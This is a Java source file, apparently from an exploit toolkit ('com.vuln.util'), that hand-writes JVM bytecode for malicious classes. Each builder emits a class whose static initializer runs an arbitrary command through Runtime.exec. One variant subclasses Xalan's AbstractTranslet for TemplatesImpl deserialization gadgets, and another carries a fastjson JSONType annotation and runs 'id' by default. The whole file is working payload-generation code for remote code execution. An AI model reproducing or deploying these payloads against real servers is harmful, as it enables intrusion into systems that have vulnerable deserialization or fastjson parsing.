package com.vuln.util;

import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.util.ArrayList;
import java.util.List;

public final class ClassPayloadBuilder {
    private ClassPayloadBuilder() {
    }

    public static byte[] buildCommandClass(String className, String command) throws IOException {
        String internalName = className.replace('.', '/');

        ConstantPool cp = new ConstantPool();
        int thisClass = cp.addClass(internalName);
        int superClass = cp.addClass("java/lang/Object");
        int codeName = cp.addUtf8("Code");

        int initName = cp.addUtf8("<init>");
        int clinitName = cp.addUtf8("<clinit>");
        int voidDesc = cp.addUtf8("()V");

        int superInit = cp.addMethodRef("java/lang/Object", "<init>", "()V");
        int getRuntime = cp.addMethodRef("java/lang/Runtime", "getRuntime", "()Ljava/lang/Runtime;");
        int exec = cp.addMethodRef("java/lang/Runtime", "exec", "(Ljava/lang/String;)Ljava/lang/Process;");
        int commandString = cp.addString(command);

        ByteArrayOutputStream raw = new ByteArrayOutputStream();
        DataOutputStream out = new DataOutputStream(raw);
        out.writeInt(0xCAFEBABE);
        out.writeShort(0);
        out.writeShort(52);
        cp.write(out);
        out.writeShort(0x0021);
        out.writeShort(thisClass);
        out.writeShort(superClass);
        out.writeShort(0);
        out.writeShort(0);
        out.writeShort(2);
        writeMethod(out, 0x0001, initName, voidDesc, codeName, 1, 1, code(0x2A, 0xB7, superInit, 0xB1));
        writeMethod(out, 0x0008, clinitName, voidDesc, codeName, 2, 0, code(0xB8, getRuntime, 0x13, commandString, 0xB6, exec, 0x57, 0xB1));
        out.writeShort(0);
        return raw.toByteArray();
    }

    public static byte[] buildCommandTranslet(String className, String command) throws IOException {
        String internalName = className.replace('.', '/');
        String superName = "com/sun/org/apache/xalan/internal/xsltc/runtime/AbstractTranslet";

        ConstantPool cp = new ConstantPool();
        int thisClass = cp.addClass(internalName);
        int superClass = cp.addClass(superName);
        int codeName = cp.addUtf8("Code");

        int initName = cp.addUtf8("<init>");
        int clinitName = cp.addUtf8("<clinit>");
        int voidDesc = cp.addUtf8("()V");
        int transformName = cp.addUtf8("transform");
        int transformOneDesc = cp.addUtf8("(Lcom/sun/org/apache/xalan/internal/xsltc/DOM;Lcom/sun/org/apache/xml/internal/dtm/DTMAxisIterator;Lcom/sun/org/apache/xml/internal/serializer/SerializationHandler;)V");
        int transformTwoDesc = cp.addUtf8("(Lcom/sun/org/apache/xalan/internal/xsltc/DOM;[Lcom/sun/org/apache/xml/internal/serializer/SerializationHandler;)V");

        int superInit = cp.addMethodRef(superName, "<init>", "()V");
        int getRuntime = cp.addMethodRef("java/lang/Runtime", "getRuntime", "()Ljava/lang/Runtime;");
        int exec = cp.addMethodRef("java/lang/Runtime", "exec", "(Ljava/lang/String;)Ljava/lang/Process;");
        int commandString = cp.addString(command);

        ByteArrayOutputStream raw = new ByteArrayOutputStream();
        DataOutputStream out = new DataOutputStream(raw);
        out.writeInt(0xCAFEBABE);
        out.writeShort(0);
        out.writeShort(52);
        cp.write(out);
        out.writeShort(0x0021);
        out.writeShort(thisClass);
        out.writeShort(superClass);
        out.writeShort(0);
        out.writeShort(0);
        out.writeShort(4);
        writeMethod(out, 0x0001, initName, voidDesc, codeName, 1, 1, code(0x2A, 0xB7, superInit, 0xB1));
        writeMethod(out, 0x0008, clinitName, voidDesc, codeName, 2, 0, code(0xB8, getRuntime, 0x13, commandString, 0xB6, exec, 0x57, 0xB1));
        writeMethod(out, 0x0001, transformName, transformOneDesc, codeName, 0, 4, code(0xB1));
        writeMethod(out, 0x0001, transformName, transformTwoDesc, codeName, 0, 3, code(0xB1));
        out.writeShort(0);
        return raw.toByteArray();
    }

    public static byte[] buildJsonTypeProbeClass(String internalName, String command, boolean jsonType, boolean execCommand) throws IOException {
        ConstantPool cp = new ConstantPool();
        int thisClass = cp.addClass(internalName);
        int superClass = cp.addClass("java/lang/Object");
        int codeName = cp.addUtf8("Code");
        int annotationsName = cp.addUtf8("RuntimeVisibleAnnotations");
        int jsonTypeDesc = cp.addUtf8("Lcom/alibaba/fastjson/annotation/JSONType;");

        int initName = cp.addUtf8("<init>");
        int clinitName = cp.addUtf8("<clinit>");
        int voidDesc = cp.addUtf8("()V");

        int superInit = cp.addMethodRef("java/lang/Object", "<init>", "()V");
        int getRuntime = cp.addMethodRef("java/lang/Runtime", "getRuntime", "()Ljava/lang/Runtime;");
        int execString = cp.addMethodRef("java/lang/Runtime", "exec", "(Ljava/lang/String;)Ljava/lang/Process;");
        int commandString = cp.addString(command == null || command.isEmpty() ? "id" : command);

        ByteArrayOutputStream raw = new ByteArrayOutputStream();
        DataOutputStream out = new DataOutputStream(raw);
        out.writeInt(0xCAFEBABE);
        out.writeShort(0);
        out.writeShort(52);
        cp.write(out);
        out.writeShort(0x0021);
        out.writeShort(thisClass);
        out.writeShort(superClass);
        out.writeShort(0);
        out.writeShort(0);
        out.writeShort(execCommand ? 2 : 1);
        writeMethod(out, 0x0001, initName, voidDesc, codeName, 1, 1, code(0x2A, 0xB7, superInit, 0xB1));
        if (execCommand) {
            writeMethod(out, 0x0008, clinitName, voidDesc, codeName, 2, 0,
                code(0xB8, getRuntime,
                    0x13, commandString,
                    0xB6, execString, 0x57, 0xB1));
        }
        out.writeShort(jsonType ? 1 : 0);
        if (jsonType) {
            out.writeShort(annotationsName);
            out.writeInt(6);
            out.writeShort(1);
            out.writeShort(jsonTypeDesc);
            out.writeShort(0);
        }
        return raw.toByteArray();
    }

    private static byte[] code(int... values) throws IOException {
        ByteArrayOutputStream raw = new ByteArrayOutputStream();
        DataOutputStream out = new DataOutputStream(raw);
        for (int i = 0; i < values.length; i++) {
            int value = values[i];
            if (value == 0xB7 || value == 0xB8 || value == 0xB6 || value == 0xBB || value == 0xBD || value == 0x13) {
                out.writeByte(value);
                out.writeShort(values[++i]);
            } else {
                out.writeByte(value);
            }
        }
        return raw.toByteArray();
    }

    private static void writeMethod(DataOutputStream out, int access, int name, int desc, int codeName,
                                    int maxStack, int maxLocals, byte[] code) throws IOException {
        out.writeShort(access);
        out.writeShort(name);
        out.writeShort(desc);
        out.writeShort(1);
        out.writeShort(codeName);
        out.writeInt(12 + code.length);
        out.writeShort(maxStack);
        out.writeShort(maxLocals);
        out.writeInt(code.length);
        out.write(code);
        out.writeShort(0);
        out.writeShort(0);
    }

    private static final class ConstantPool {
        private final List<Entry> entries = new ArrayList<>();

        int addUtf8(String value) {
            entries.add(out -> {
                out.writeByte(1);
                out.writeUTF(value);
            });
            return entries.size();
        }

        int addClass(String name) {
            int nameIndex = addUtf8(name);
            entries.add(out -> {
                out.writeByte(7);
                out.writeShort(nameIndex);
            });
            return entries.size();
        }

        int addString(String value) {
            int valueIndex = addUtf8(value);
            entries.add(out -> {
                out.writeByte(8);
                out.writeShort(valueIndex);
            });
            return entries.size();
        }

        int addNameAndType(String name, String desc) {
            int nameIndex = addUtf8(name);
            int descIndex = addUtf8(desc);
            entries.add(out -> {
                out.writeByte(12);
                out.writeShort(nameIndex);
                out.writeShort(descIndex);
            });
            return entries.size();
        }

        int addMethodRef(String owner, String name, String desc) {
            int ownerIndex = addClass(owner);
            int nameTypeIndex = addNameAndType(name, desc);
            entries.add(out -> {
                out.writeByte(10);
                out.writeShort(ownerIndex);
                out.writeShort(nameTypeIndex);
            });
            return entries.size();
        }

        void write(DataOutputStream out) throws IOException {
            out.writeShort(entries.size() + 1);
            for (Entry entry : entries) {
                entry.write(out);
            }
        }
    }

    private interface Entry {
        void write(DataOutputStream out) throws IOException;
    }
}
